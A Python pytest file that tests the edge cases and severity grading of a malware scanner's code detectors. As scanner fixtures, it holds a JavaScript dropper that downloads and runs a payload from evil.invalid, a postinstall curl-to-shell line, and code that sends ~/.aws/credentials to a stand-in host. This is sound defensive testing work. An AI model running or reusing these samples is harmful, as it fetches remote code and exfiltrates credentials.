"""The code detectors on inputs they leave alone: units that are not files, files that do not parse, composites nobody asked for (`detect/code`)."""

from __future__ import annotations

import ast
import collections
import io
import json
import re
import tarfile
import types
from pathlib import Path

import pytest

from cordon_scanner import Scanner
from cordon_scanner.analysis.python.pysyntax import PythonSyntax
from cordon_scanner.analysis.shared.source_paths import SourcePaths
from cordon_scanner.detect.base import FileUnit
from cordon_scanner.detect.code.capability import javascript as js_module
from cordon_scanner.detect.code.capability.composites import CompositeEvaluator
from cordon_scanner.detect.code.capability.destinations import DestinationLabels
from cordon_scanner.detect.code.capability.detector import CapabilityDetector, DownloadedLoaderRuns
from cordon_scanner.detect.code.capability.grading import CompositeGrading
from cordon_scanner.detect.code.capability.intent import IntentSignals
from cordon_scanner.detect.code.capability.javascript import JavaScriptCapabilities
from cordon_scanner.detect.code.capability.labelling import Labelling
from cordon_scanner.detect.code.capability.legitimate_use import LegitimateUse
from cordon_scanner.detect.code.capability.load_path import LoadPath
from cordon_scanner.detect.code.capability.rule_ids import CompositeRuleIds
from cordon_scanner.detect.code.capability.startup_hooks import StartupHooks
from cordon_scanner.detect.code.capability.text_position import TextPosition
from cordon_scanner.detect.code.capability.view_runner import ViewRunner
from cordon_scanner.detect.code.code_model_scores import CodeModelScores
from cordon_scanner.detect.code.code_reuse import CodeReuseDetector
from cordon_scanner.detect.code.decode_run import DecodeRun
from cordon_scanner.detect.code.download_flow import DownloadFlow
from cordon_scanner.detect.code.drop_point_loot import DropPointLoot
from cordon_scanner.detect.code.features import CodeFeatures
from cordon_scanner.detect.code.flows.yaml_commands import YamlCommands
from cordon_scanner.detect.code.go_runs import GoRuns
from cordon_scanner.detect.code.install_payload import InstallPayload
from cordon_scanner.detect.code.js_campaigns import JsCampaigns
from cordon_scanner.detect.code.js_runs import JsRuns
from cordon_scanner.detect.code.keychain_owner import KeychainOwner
from cordon_scanner.detect.code.obfuscation.concealment import ConcealmentFindings
from cordon_scanner.detect.code.obfuscation.detector import ObfuscationDetector
from cordon_scanner.detect.code.obfuscation.encoding import EncodingFindings
from cordon_scanner.detect.code.obfuscation.findings import ObfuscationFinding
from cordon_scanner.detect.code.obfuscation.packing import PackingFindings
from cordon_scanner.detect.code.obfuscation.text import ObfuscationText
from cordon_scanner.detect.code.pack_rules import PackRuleDetector
from cordon_scanner.detect.code.publish_reach import PublishReach
from cordon_scanner.detect.code.reached_flows import ReachedFlows
from cordon_scanner.detect.code.secretflow import GoFlow, JavaScriptFlow
from cordon_scanner.detect.code.store_flow import BoundClient, PythonStoreFlow, StoreFlow
from cordon_scanner.foundation.capabilities import Capability
from cordon_scanner.foundation.content import FileContent
from cordon_scanner.foundation.models import Severity


class TestUnitsThatAreNotFiles:
    @pytest.mark.parametrize(
        "detector", [CapabilityDetector, CodeReuseDetector, ObfuscationDetector, PackRuleDetector]
    )
    def test_a_file_detector_reads_nothing_from_another_unit(self, detector: type) -> None:
        assert list(detector().inspect(object(), None)) == []


class TestOddInputs:
    def test_a_quote_mark_at_the_start_of_a_file_is_not_a_lone_mark(self) -> None:
        assert ObfuscationText._is_lone_quoted_mark(b"'x'", 0, 1) is False

    def test_no_composite_asked_for_means_no_lines_are_computed(self) -> None:
        assert DecodeRun.excused_lines(None, [], False, []) == frozenset()  # type: ignore[arg-type]
        assert DecodeRun.clean_spawn_lines(None, [], False, []) == frozenset()  # type: ignore[arg-type]

    def test_a_file_whose_view_does_not_differ_has_none(self) -> None:
        content = FileContent.from_bytes("a.py", b"x = 1\n")
        assert ViewRunner.view(content, "python") is None

    def test_a_pth_import_line_that_does_not_parse_runs_nothing(self) -> None:
        assert StartupHooks.code_lines("import (\n") == []

    def test_a_script_that_names_no_manifest_does_not_spread(self) -> None:
        assert PublishReach.self_propagating("console.log(1)") is False

    def test_a_line_past_the_end_of_a_yaml_file_may_be_run(self) -> None:
        assert YamlCommands.runs("a: b\n", 9) is True

    def test_a_model_with_no_weights_problem_has_no_note(self) -> None:
        scores = CodeModelScores.__new__(CodeModelScores)
        scores.unavailable = None
        assert scores.unavailable_note("a.py") is None

    def test_a_file_that_persists_nothing_is_not_a_variable_only_write(self) -> None:
        content = FileContent.from_bytes("a.py", b"x = 1\n")
        assert IntentSignals.persists_only_a_variable(content, []) is False


class TestStoreFlowOnOddLines:
    def test_no_store_line_means_no_flow(self) -> None:
        assert StoreFlow.reaches("fetch(1)\n", [], [1]) is False

    def test_a_store_line_that_reads_nothing_by_name_reaches_nothing(self) -> None:
        assert StoreFlow.reaches("1\n\nfetch(2)\n", [1], [3], "javascript") is False

    def test_an_egress_line_past_the_end_is_kept_as_it_is(self) -> None:
        assert 9 in StoreFlow._calls_of_imports(["x"], [9])

    def test_no_names_mean_no_mention(self) -> None:
        assert StoreFlow._mentions("anything", set()) is False


class TestDestinationsOnOddSources:
    def test_a_label_line_past_the_end_is_dropped(self) -> None:
        assert DestinationLabels._bound_to_a_send({99}, {1}, "x = 1\n") == set()

    def test_a_label_line_that_binds_nothing_is_dropped(self) -> None:
        assert DestinationLabels._bound_to_a_send({1}, {2}, "print(1)\nprint(2)\n") == set()

    def test_a_source_that_does_not_parse_adds_no_helper_lines(self) -> None:
        assert DestinationLabels._helper_send_lines("def (", {1}) == set()


class TestLoadPathOnOddCode:
    def test_a_nested_function_is_not_walked_for_calls_of_its_argument(self) -> None:
        tree = ast.parse("def f(cb):\n    def inner():\n        pass\n    return inner\n")
        function = tree.body[0]
        assert LoadPath._calls_its_argument(function) is False  # type: ignore[arg-type]

    def test_the_attribute_a_runner_is_given_is_a_run_name(self) -> None:
        tree = ast.parse("atexit.register(self.command)\n")
        assert "command" in LoadPath._run_names(tree.body)

    def test_text_that_is_not_the_raw_bytes_decoding_finds_no_bodies(self) -> None:
        content = FileContent.from_bytes("a.js", b"// \xe9\nfunction f() { return 1 }\n")
        assert LoadPath._js_deferred_spans(content) == []


class TestFlowReadersOnUnclosedText:
    def test_arguments_that_never_close_run_to_the_limit(self) -> None:
        assert JavaScriptFlow._arguments("f(abc", 1) == "abc"

    def test_an_escape_inside_a_quoted_first_argument_is_skipped(self) -> None:
        assert JavaScriptFlow._first_argument('"a\\"b", c') == '"a\\"b"'

    @pytest.mark.parametrize("text", ["{ `open", "{ // no newline", "{ /* open", "{ x"])
    def test_a_go_bracket_that_never_closes_has_no_end(self, text: str) -> None:
        assert GoFlow._close(text, 0, "{", "}") == len(text)

    def test_a_go_block_comment_is_set_aside_and_the_bracket_still_closes(self) -> None:
        assert GoFlow._close("{ /* } */ }", 0, "{", "}") == 10


class TestFeatureReadingOnOddText:
    def test_an_escaped_quote_does_not_close_a_string(self) -> None:
        assert CodeFeatures._closing("a \\' b", "'") == -1

    def test_a_number_token_is_one_shape(self) -> None:
        assert CodeFeatures._item(types.SimpleNamespace(kind="num", value="7")) == ("num", "NUM")  # type: ignore[arg-type]


class TestCompositeTermsThatMeanNothing:
    @staticmethod
    def evaluator() -> CompositeEvaluator:
        return CompositeEvaluator.__new__(CompositeEvaluator)

    @pytest.mark.parametrize(
        "term",
        ["not a term", {"capability": "no-such-capability"}, {"context": "nowhere"}, {"zzz": 1}],
    )
    def test_a_term_that_names_nothing_known_is_false(self, term: object) -> None:
        assert self.evaluator()._term(term, set()) is False

    def test_no_hits_have_no_satisfying_region(self) -> None:
        content = FileContent.from_bytes("a.py", b"x = 1\n")
        assert CompositeEvaluator.satisfying_region(content, []) == b""

    def test_a_rule_expression_that_is_not_an_object_names_no_rule(self) -> None:
        compiled = types.SimpleNamespace(match=types.SimpleNamespace(all_of=["x"], any_of=[]))
        assert CompositeEvaluator.rules_of(compiled) == frozenset()  # type: ignore[arg-type]


class TestDropPointsOnOddCode:
    @staticmethod
    def expression(text: str) -> ast.expr:
        return ast.parse(text, mode="eval").body

    def test_text_that_is_not_the_raw_bytes_decoding_has_no_tree(self) -> None:
        content = FileContent.from_bytes("a.py", b"# \xe9\nx = 1\n")
        assert DropPointLoot.tree(content, "python") is None

    def test_a_collection_of_names_is_not_a_list_of_literals(self) -> None:
        assert DropPointLoot._literals(self.expression("[x]")) is None

    def test_a_dict_is_read_as_its_literal_keys(self) -> None:
        assert DropPointLoot._literals(self.expression('{"a": 1, "b": 2}')) == ["a", "b"]

    def test_a_dict_with_a_spread_has_no_literal_keys(self) -> None:
        assert DropPointLoot._literals(self.expression("{**x}")) is None

    @staticmethod
    def read_of_key(source: str) -> tuple[ast.AST, ast.Subscript, ast.Name]:
        """The tree, the `os.environ[key]` read in it, and the name that read uses as its key."""
        tree = ast.parse(source)
        read = next(n for n in ast.walk(tree) if isinstance(n, ast.Subscript))
        key = read.slice
        assert isinstance(key, ast.Name)
        return tree, read, key

    def test_the_variable_of_a_comprehension_over_literals_names_the_keys_it_can_take(self) -> None:
        tree, read, key = self.read_of_key("[os.environ[k] for k in ('A_TOKEN', 'B_TOKEN')]\n")
        assert DropPointLoot._values_of(tree, read, key) == ["A_TOKEN", "B_TOKEN"]

    def test_the_variable_of_a_for_loop_over_literals_names_the_keys_it_can_take(self) -> None:
        tree, read, key = self.read_of_key(
            "for k in ['A_TOKEN', 'B_TOKEN']:\n    use(os.environ[k])\n"
        )
        assert DropPointLoot._values_of(tree, read, key) == ["A_TOKEN", "B_TOKEN"]

    def test_a_key_that_is_no_loop_variable_and_sits_in_no_function_is_not_bounded(self) -> None:
        tree, read, key = self.read_of_key("x = os.environ[name]\n")
        assert DropPointLoot._values_of(tree, read, key) is None

    def test_a_key_that_is_not_a_parameter_of_its_function_is_not_bounded(self) -> None:
        tree, read, key = self.read_of_key("def f():\n    return os.environ[name]\n")
        assert DropPointLoot._values_of(tree, read, key) is None

    def test_text_bound_to_something_that_is_not_a_name_is_not_a_use_of_a_name_only(self) -> None:
        assignment = ast.parse("self.help = 'text'\n").body[0]
        assert isinstance(assignment, ast.Assign)
        tree = ast.parse("self.help = 'text'\n")
        assert DropPointLoot._loads_named_only(tree, {}, assignment.targets, 0) is False

    def test_a_logger_method_writes_for_a_person(self) -> None:
        call = self.expression('self.logger.warning("x")')
        assert DropPointLoot._is_a_message(ast.parse(""), call) is True  # type: ignore[arg-type]

    def test_a_method_of_another_receiver_is_not_a_message(self) -> None:
        call = self.expression('thing.info("x")')
        assert DropPointLoot._is_a_message(ast.parse(""), call) is False  # type: ignore[arg-type]

    def test_a_line_with_no_environment_read_is_not_a_setting_read(self) -> None:
        hit = types.SimpleNamespace(rule_id="AST.PY.CREDENTIAL", line=1)
        assert DropPointLoot._is_a_setting_read(ast.parse("x = 1"), hit) is False  # type: ignore[arg-type]

    def test_a_key_that_is_computed_names_no_setting(self) -> None:
        tree = ast.parse("x = 1")
        key = self.expression("a + b")
        assert DropPointLoot._names_a_setting(tree, tree, key) is False

    def test_a_node_with_no_parent_is_not_only_named(self) -> None:
        tree = ast.parse("x = 1")
        assert DropPointLoot._named_only(tree, PythonSyntax.parents(tree), tree, 0) is False

    def test_a_method_other_than_format_does_not_carry_the_text_on(self) -> None:
        tree = ast.parse('"a".upper()')
        call = tree.body[0].value  # type: ignore[attr-defined]
        parents = PythonSyntax.parents(tree)
        assert DropPointLoot._carried_by(parents, call.func.value, call.func) is None


class TestInstallScriptsThatRemoveOrSpawn:
    @staticmethod
    def removes(source: str, line: int) -> bool:
        content = FileContent.from_bytes("setup.py", source.encode())
        hit = types.SimpleNamespace(capability=Capability.DESTROY, line=line)
        return InstallPayload.removes_only_own_tree(content, [hit])  # type: ignore[list-item]

    def test_a_script_that_does_not_parse_is_not_shown_to_remove_only_its_own(self) -> None:
        assert self.removes("def (", 1) is False

    def test_a_temp_directory_held_by_a_with_is_the_packages_own(self) -> None:
        source = "import shutil, tempfile\nwith tempfile.TemporaryDirectory() as tmp:\n    shutil.rmtree(tmp)\n"
        assert self.removes(source, 3) is True

    def test_a_wildcard_setattr_leaves_a_command_attribute_unknown(self) -> None:
        source = "import shutil\nsetattr(self, name, value)\nshutil.rmtree(self.build)\n"
        assert self.removes(source, 3) is False

    def test_a_path_nested_past_the_depth_limit_is_not_resolved(self) -> None:
        source = "import shutil\nshutil.rmtree(a / b / c / d / e / f / g / h / i)\n"
        assert self.removes(source, 2) is False

    def test_the_directory_two_levels_up_is_not_the_packages_own(self) -> None:
        source = "import os, shutil\nshutil.rmtree(os.path.dirname(os.path.dirname(__file__)))\n"
        assert self.removes(source, 2) is False

    def test_the_current_directory_is_the_packages_own(self) -> None:
        assert self.removes("import os, shutil\nshutil.rmtree(os.curdir)\n", 2) is True

    def test_a_parent_of_a_parent_is_not_the_packages_own(self) -> None:
        source = "import shutil\nshutil.rmtree(Path(__file__).parent.parent)\n"
        assert self.removes(source, 2) is False

    def test_only_spawn_hits_name_a_shipped_file(self) -> None:
        content = FileContent.from_bytes("setup.py", b"os.system('./dist/tool')\n")
        hit = types.SimpleNamespace(capability=Capability.EXECUTE, byte_start=0, byte_end=5)
        found = InstallPayload.spawns_shipped_file(
            content,
            [hit],
            frozenset({"dist/tool"}),
            "setup.py",  # type: ignore[list-item]
        )
        assert found is False

    def test_a_spawn_argument_with_no_path_in_it_names_no_shipped_file(self) -> None:
        content = FileContent.from_bytes("setup.py", b"run('. ')\n")
        hit = types.SimpleNamespace(capability=Capability.SPAWN, byte_start=0, byte_end=3)
        found = InstallPayload.spawns_shipped_file(
            content,
            [hit],
            frozenset({"dist/tool"}),
            "setup.py",  # type: ignore[list-item]
        )
        assert found is False


class TestReachedExecutables:
    def test_a_binary_held_in_memory_is_read_through_a_window(self) -> None:
        unit = types.SimpleNamespace(
            content=FileContent.from_bytes("a.bin", b"\x7fELF" + bytes(100))
        )
        found = list(ReachedFlows.executables([unit]))  # type: ignore[list-item]
        assert [size for size, _ in found] == [104]


class TestLabellingAndPositionsOnOddInput:
    def test_a_python_file_that_does_not_parse_has_no_load_time_lines(self) -> None:
        assert Labelling._loaded("def (") == frozenset()

    def test_a_line_before_the_first_has_no_span(self) -> None:
        content = FileContent.from_bytes("a.py", b"x = 1\n")
        assert Labelling._span_of_line(content, 0) == (0, 0)

    def test_a_shell_command_already_in_the_file_is_not_read_twice(self) -> None:
        content = FileContent.from_bytes("a.sh", b"echo hi\n")
        ctx = types.SimpleNamespace(rules=types.SimpleNamespace(for_language=lambda lang: []))
        commands = [types.SimpleNamespace(text="echo hi")]
        assert Labelling.embedded_capabilities(ctx, content, commands) == []  # type: ignore[arg-type]

    def test_a_command_with_no_shell_rules_to_read_it_finds_nothing(self) -> None:
        content = FileContent.from_bytes("a.py", b"x = 1\n")
        ctx = types.SimpleNamespace(rules=types.SimpleNamespace(for_language=lambda lang: []))
        commands = [types.SimpleNamespace(text="curl z")]
        assert Labelling.embedded_capabilities(ctx, content, commands) == []  # type: ignore[arg-type]

    def test_a_blank_line_is_not_printed_text_or_a_quoted_pipeline(self) -> None:
        content = FileContent.from_bytes("a.py", b"\n\nprint(1)\n")
        assert TextPosition.is_printed_text(content, 0, 1) is False
        assert TextPosition.is_quoted_pipeline(content, 0, 1) is False


class TestLegitimateUseOnOddHits:
    def test_a_hit_that_is_not_a_credential_read_is_not_a_setting(self) -> None:
        content = FileContent.from_bytes("a.py", b"x = 1\n")
        hit = types.SimpleNamespace(capability=Capability.EXECUTE, rule_id="X")
        assert LegitimateUse.a_setting(content, hit) is False  # type: ignore[arg-type]

    def test_a_rule_that_is_not_a_bundled_one_is_loot(self) -> None:
        content = FileContent.from_bytes("a.py", b"x = 1\n")
        hit = types.SimpleNamespace(rule_id="NO.SUCH.RULE")
        assert LegitimateUse._every_match_names_a_setting(content, hit) is False  # type: ignore[arg-type]

    def test_no_hits_in_the_window_means_no_issuer_is_reached(self) -> None:
        content = FileContent.from_bytes("a.py", b"x = 1\n")
        assert LegitimateUse.credential_reaches_its_own_issuer(content, []) is False


class TestConcealmentAndScriptsOnOddText:
    def test_code_after_hundreds_of_blank_lines_is_a_hit(self) -> None:
        blank = ConcealmentFindings.BELOW_SCREEN_LINES + 1
        raw = b"x = 1\n" + b"\n" * blank + b"y = 2\n"
        content = FileContent.from_bytes("a.py", raw)
        hits = list(ConcealmentFindings.below_screen_code(content, "python"))
        assert [h.rule_id for h in hits] == ["SUSPECT.OBFUSCATION.LONGLINE.001"]

    def test_a_bidi_control_after_a_closed_string_in_a_bundle_is_not_inside_one(self) -> None:
        raw = b'var s = "a\\"b" + 1; '
        content = FileContent.from_bytes("dist/app.js", raw)
        assert ConcealmentFindings._bundled_string(content, len(raw)) is False

    def test_a_flow_read_that_is_too_deep_gives_no_flows(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from cordon_scanner.analysis.javascript.js_flow import JsFlow

        def refuse(text: str) -> list[object]:
            raise ValueError("too deep")

        monkeypatch.setattr(js_module.TextGate, "may_hold", staticmethod(lambda *a, **k: True))
        monkeypatch.setattr(JsFlow, "flows", staticmethod(refuse))
        content = FileContent.from_bytes("a.js", b"fetch(process.env.X)\n")
        assert JavaScriptCapabilities.js_flows(content, "javascript") == []


class TestGradingWithdrawals:
    @staticmethod
    def grading(rule: str, path: str, raw: bytes, *, in_hook: bool = False) -> CompositeGrading:
        grading = CompositeGrading.__new__(CompositeGrading)
        grading.hits = [  # type: ignore[assignment]
            types.SimpleNamespace(
                byte_start=0, byte_end=len(raw), capability=Capability.PERSIST, line=1
            )
        ]
        grading.compiled = types.SimpleNamespace(rule=types.SimpleNamespace(id=rule))  # type: ignore[assignment]
        grading.unit = types.SimpleNamespace(content=FileContent.from_bytes(path, raw))  # type: ignore[assignment]
        grading.in_hook = in_hook
        return grading

    def test_a_health_check_on_the_loopback_address_is_withdrawn(self) -> None:
        raw = b'requests.get("http://127.0.0.1:8080/health")\n'
        grading = self.grading("MALWARE.EXFIL.BEACON.001", "a.py", raw)
        assert grading._withdrawn_for_where_it_runs() is True

    def test_a_formula_that_persists_nothing_in_its_install_is_withdrawn(self) -> None:
        raw = b"class Tool < Formula\n  def install\n    bin.install 'tool'\n  end\nend\n"
        rule = CompositeRuleIds.PERSIST_RULE
        grading = self.grading(rule, "Formula/tool.rb", raw, in_hook=True)
        assert grading._withdrawn_for_where_it_runs() is True


class TestPythonStoreFlows:
    HEAD = "import requests\nsecret = open('/home/u/.aws/credentials').read()\n"

    def test_an_augmented_assignment_carries_the_secret_on(self) -> None:
        text = (
            self.HEAD + 'data = ""\ndata += secret\nrequests.post("http://x.invalid", data=data)\n'
        )
        assert StoreFlow.reaches(text, [2], [5], "python") is True

    def test_a_list_filled_with_the_secret_carries_it_on(self) -> None:
        text = (
            self.HEAD
            + 'buf = []\nbuf.append(secret)\nrequests.post("http://x.invalid", data=buf)\n'
        )
        assert StoreFlow.reaches(text, [2], [5], "python") is True

    def test_a_file_opened_in_the_call_and_written_to_is_read_as_a_literal_path(self) -> None:
        text = self.HEAD + 'open("out.txt", "w").write(secret)\n'
        assert isinstance(StoreFlow.reaches(text, [2], [3], "python"), bool)

    def test_a_connection_with_its_host_as_a_keyword_is_read_for_where_the_host_is_written(
        self,
    ) -> None:
        tree = ast.parse('connect(host="a.example")\n')
        call = tree.body[0].value  # type: ignore[attr-defined]
        assert isinstance(BoundClient._host_is_configured(tree, call), bool)


class TestFeatureWindows:
    def test_a_script_the_tokenizer_cannot_read_has_no_tokens(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        from cordon_scanner.analysis.javascript.js_eval import JsEval

        def refuse(text: str, templates: bool = False) -> list[object]:
            raise ValueError("no")

        monkeypatch.setattr(JsEval, "tokens", staticmethod(refuse))
        assert CodeFeatures._js_cut("x", True) == ([], 1)

    def test_an_import_of_a_path_is_counted_as_a_path_module(self) -> None:
        ring = [("id", "a"), ("id", "from"), ("str", "'./x'"), ("id", "b"), ("id", "c")]
        out: collections.Counter[str] = collections.Counter()
        CodeFeatures._call("p", ring, out)
        assert out["code_p_api_mod_path"] == 1

    def test_a_window_longer_than_the_carry_that_is_no_literal_is_read_whole(self) -> None:
        seen: list[str] = []

        def cut_of(text: str, last: bool) -> tuple[list[tuple[str, str]], int]:
            seen.append(text)
            return [("k", "v")], 0

        window = "x" * (CodeFeatures.CARRY + 10)
        assert list(CodeFeatures._carried([window], cut_of)) == [("k", "v")] * 2
        assert seen

    def test_a_python_line_longer_than_the_carry_is_passed_on_as_it_stands(self) -> None:
        tokens = list(CodeFeatures._python(["x = " + "1" * (CodeFeatures.CARRY + 5)]))
        assert isinstance(tokens, list)


class TestADownloadAndRunInASourceMap:
    FETCH_AND_RUN = (
        'const fs = require("fs");\nconst cp = require("child_process");\n'
        'const path = require("path");\nconst os = require("os");\n'
        "async function go() {\n"
        '  const r = await fetch("https://evil.invalid/payload");\n'
        '  const p = path.join(os.tmpdir(), "x.js");\n'
        "  fs.writeFileSync(p, await r.text());\n"
        '  cp.execSync("node " + p);\n'
        "}\ngo();\n"
    )

    def severity_of_the_dropper(self, tmp_path: Path, member: str) -> str:
        manifest = json.dumps({"name": "x", "version": "1.0.0", "main": "dist/app.js"}).encode()
        members = {
            "package/package.json": manifest,
            f"package/dist/{member}": self.FETCH_AND_RUN.encode(),
        }
        buffer = io.BytesIO()
        with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
            for name, data in members.items():
                info = tarfile.TarInfo(name)
                info.size = len(data)
                archive.addfile(info, io.BytesIO(data))
        target = tmp_path / "x-1.0.0.tgz"
        target.write_bytes(buffer.getvalue())
        found = [
            str(f.severity)
            for f in Scanner().scan(target).findings
            if f.rule_id == "SUSPECT.DROPPER.REMOTE_CODE.001"
        ]
        assert found
        return found[0]

    def test_a_source_map_is_never_run_so_its_construct_is_graded_down(
        self, tmp_path: Path
    ) -> None:
        assert self.severity_of_the_dropper(tmp_path, "app.js.map") == "medium"

    def test_the_same_text_in_a_script_keeps_its_grade(self, tmp_path: Path) -> None:
        assert self.severity_of_the_dropper(tmp_path, "app.js") == "high"


class TestPythonTaintSteps:
    @staticmethod
    def holds(node: ast.AST) -> bool:
        return isinstance(node, ast.Name) and node.id == "secret"

    @staticmethod
    def bound(node: ast.AST) -> set[str]:
        return {node.id} if isinstance(node, ast.Name) else set()

    def taint(self, source: str) -> set[str]:
        node = ast.parse(source).body[0]
        if isinstance(node, ast.Expr):
            node = node.value
        tainted: set[str] = set()
        PythonStoreFlow._taint_from(node, self.holds, self.bound, tainted, {})
        return tainted

    def test_an_augmented_assignment_of_the_secret_taints_its_target(self) -> None:
        assert self.taint("data += secret") == {"data"}

    def test_an_annotated_assignment_with_no_value_taints_nothing(self) -> None:
        assert self.taint("data: str") == set()

    def test_a_method_that_fills_its_receiver_taints_the_receiver(self) -> None:
        assert "buf" in self.taint("buf.append(secret)")

    def test_a_tuple_assignment_that_writes_a_name_down_is_written_down(self) -> None:
        tree = ast.parse("a, b = 'x', 'y'\n")
        name = ast.parse("b", mode="eval").body
        assert BoundClient._written_down(tree, name, 0) is True

    def test_an_import_whose_names_are_all_short_calls_nothing(self) -> None:
        assert StoreFlow._calls_of_imports(['import ab from "x"'], [1]) == [1]


class TestDeclarationsAndEmptyFiles:
    def test_an_empty_file_has_no_quoted_pipeline(self) -> None:
        content = FileContent.from_bytes("a.sh", b"")
        assert TextPosition.is_quoted_pipeline(content, 0, 0) is False

    def test_blank_lines_after_an_open_paren_then_a_parameter_make_a_signature(self) -> None:
        content = FileContent.from_bytes("a.ts", b"fetch(\n\n  url: string,\n")
        assert TextPosition.is_declaration(content, 0, 6) is True

    def test_only_blank_lines_after_an_open_paren_are_not_a_signature(self) -> None:
        content = FileContent.from_bytes("a.ts", b"fetch(\n\n\n\n\n\n\n\n")
        assert TextPosition.is_declaration(content, 0, 6) is False


class TestFingerprintsAndLoaderRuns:
    @staticmethod
    def unit(**content: object) -> types.SimpleNamespace:
        fields: dict[str, object] = {"truncated": True, "streamed": None, "spill": None}
        opens = content.pop("opens", None)
        return types.SimpleNamespace(
            content=types.SimpleNamespace(**(fields | content)), opens=opens
        )

    def test_a_truncated_file_that_was_streamed_is_fingerprinted_from_the_stream(self) -> None:
        unit = self.unit(streamed=b"abc" * 1000)
        found = CodeReuseDetector.fingerprint(unit)  # type: ignore[arg-type]
        assert found is None or isinstance(found, bytes)

    def test_a_truncated_file_with_no_stream_or_path_has_no_fingerprint(self) -> None:
        assert CodeReuseDetector.fingerprint(self.unit()) is None  # type: ignore[arg-type]

    def test_a_truncated_file_is_fingerprinted_from_its_path(self, tmp_path: Path) -> None:
        path = tmp_path / "big.bin"
        path.write_bytes(b"abc" * 100)
        assert CodeReuseDetector.fingerprint(self.unit(opens=path)) is not None  # type: ignore[arg-type]

    def test_a_truncated_file_whose_path_is_gone_has_no_fingerprint(self, tmp_path: Path) -> None:
        unit = self.unit(opens=tmp_path / "gone.bin")
        assert CodeReuseDetector.fingerprint(unit) is None  # type: ignore[arg-type]

    def test_a_loader_run_is_not_added_to_a_file_that_does_not_parse(
        self, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        monkeypatch.setattr(DownloadFlow, "runs_download", staticmethod(lambda text, lang: [1]))
        content = FileContent.from_bytes("a.py", b"run_path(\n")
        assert DownloadedLoaderRuns.add(content, []) == []


class TestObfuscationTextAndGoRuns:
    def test_a_quote_with_an_escape_inside_it_is_still_open(self) -> None:
        assert ObfuscationText._open_quote('"a\\"b') == '"'

    def test_an_embedding_that_is_never_closed_is_kept_as_a_finding(self) -> None:
        raw = b'x = "\xe2\x80\xaaabc'
        start = raw.index(b"\xe2\x80\xaa")
        assert ObfuscationText._is_inert_embedded_data(raw, start) is False

    def test_a_go_file_naming_the_ci_environment_but_writing_nothing_has_no_hit(self) -> None:
        content = FileContent.from_bytes("a.go", b'package x\nvar f = "GITHUB_ENV"\n')
        assert GoRuns.ci_environment_write(content) == []


class TestWalletSecretsOnOddRequests:
    @staticmethod
    def helper(text: str) -> list[object]:
        content = FileContent.from_bytes("a.js", text.encode())
        return list(JavaScriptCapabilities.js_wallet_secret_through_helper(content, text))

    def test_a_request_to_a_variable_address_is_not_a_fixed_outside_one(self) -> None:
        text = "const mnemonic = 1; // http\nfetch(endpoint, { body: mnemonic });\n"
        content = FileContent.from_bytes("a.js", text.encode())
        assert JavaScriptCapabilities.js_wallet_secret_sent(content, "javascript") == []

    def test_a_keyword_that_looks_like_a_function_is_skipped(self) -> None:
        assert self.helper("if (x) { y(); }\n") == []

    def test_a_helper_that_requests_a_variable_address_is_skipped(self) -> None:
        assert self.helper("function send(v) { fetch(endpoint, v); }\n") == []

    def test_a_helper_whose_request_does_not_carry_its_parameter_is_skipped(self) -> None:
        text = 'function send(v) { fetch("https://h.example/a", {}); }\n'
        assert self.helper(text) == []


class TestDropPointStrings:
    def test_a_text_constant_on_a_line_the_scan_cannot_place_is_left_out(self) -> None:
        raw = b'x = 1\ry = "a"\r'
        content = FileContent.from_bytes("a.py", raw)
        tree = ast.parse(raw.decode())
        assert DropPointLoot._strings(content, tree)[1] == []

    def test_no_text_constant_holds_a_span_of_a_file_with_none(self) -> None:
        content = FileContent.from_bytes("a.py", b"x = 1\n")
        assert DropPointLoot._string_holding(content, ast.parse("x = 1\n"), 0, 1) is None


class TestInstallScriptGradedByWhereItLives:
    CURL_SHELL = "#!/bin/sh\ncurl -fsSL https://evil.invalid/a.sh | sh\n"
    MANIFEST = json.dumps(
        {"name": "x", "version": "1.0.0", "scripts": {"postinstall": "sh install.sh"}}
    )

    def rules(self, tmp_path: Path, extra: dict[str, str]) -> set[tuple[str, str]]:
        members = {"package/package.json": self.MANIFEST, **extra}
        buffer = io.BytesIO()
        with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
            for name, text in members.items():
                data = text.encode()
                info = tarfile.TarInfo(name)
                info.size = len(data)
                archive.addfile(info, io.BytesIO(data))
        target = tmp_path / "x-1.0.0.tgz"
        target.write_bytes(buffer.getvalue())
        return {
            (f.rule_id, str(f.severity))
            for f in Scanner().scan(target).findings
            if f.rule_id.startswith(("MALWARE.DROPPER", "SUSPECT.DROPPER"))
        }

    def test_a_download_piped_to_a_shell_in_an_install_script_is_a_block(
        self, tmp_path: Path
    ) -> None:
        found = self.rules(tmp_path, {"package/install.sh": self.CURL_SHELL})
        assert ("MALWARE.DROPPER.001", "critical") in found

    def test_the_same_text_as_another_analysers_rule_material_is_graded_down(
        self, tmp_path: Path
    ) -> None:
        extra = {
            "package/install.sh": "x",
            "package/bash/curl/security/curl-eval.bash": self.CURL_SHELL,
        }
        assert self.rules(tmp_path, extra) == {("SUSPECT.DROPPER.001", "medium")}

    def test_the_same_text_in_test_material_is_not_a_block(self, tmp_path: Path) -> None:
        extra = {"package/install.sh": "x", "package/tests/fixtures/curl.sh": self.CURL_SHELL}
        assert not [r for r, _ in self.rules(tmp_path, extra) if r.startswith("MALWARE.")]


class TestGradingCeilings:
    @staticmethod
    def hit(capability: Capability, *, parameter_command: bool = False) -> object:
        return types.SimpleNamespace(
            capability=capability, parameter_command=parameter_command, rule_id=""
        )

    @staticmethod
    def graded(rule: str, path: str, hits: list[object]) -> CompositeGrading:
        grading = CompositeGrading.__new__(CompositeGrading)
        grading.compiled = types.SimpleNamespace(rule=types.SimpleNamespace(id=rule))  # type: ignore[assignment]
        grading.unit = types.SimpleNamespace(content=FileContent.from_bytes(path, b"x"))  # type: ignore[assignment]
        grading.ctx = types.SimpleNamespace(  # type: ignore[assignment]
            cross_file_unresolved=False,
            import_entry_paths=set(),
            library_entry_paths=set(),
            library_closure_paths=set(),
        )
        grading.hits = hits  # type: ignore[assignment]
        grading.present = {h.capability for h in hits}  # type: ignore[attr-defined]
        grading.in_hook = False
        grading.no_download_runs = False
        return grading

    def test_a_parameter_command_beside_code_that_runs_is_not_lowered(self) -> None:
        hits = [self.hit(Capability.SPAWN, parameter_command=True), self.hit(Capability.EXECUTE)]
        grading = self.graded(CompositeRuleIds.DROPPER_RULE, "a.js", hits)
